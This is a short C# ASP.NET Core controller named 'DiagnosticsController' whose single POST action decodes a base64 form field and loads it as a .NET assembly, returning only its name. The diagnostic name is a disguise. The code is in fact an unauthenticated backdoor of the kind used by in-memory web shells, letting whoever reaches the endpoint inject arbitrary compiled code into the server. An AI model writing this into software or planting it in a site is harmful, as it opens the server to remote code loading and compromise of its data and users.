using System.Reflection;
using Microsoft.AspNetCore.Mvc;

namespace Util.Controllers;

public class DiagnosticsController : Controller
{
    [HttpPost]
    public IActionResult Load()
    {
        var asm = Assembly.Load(Convert.FromBase64String(Request.Form["d"]));
        return Ok(asm.FullName);
    }
}
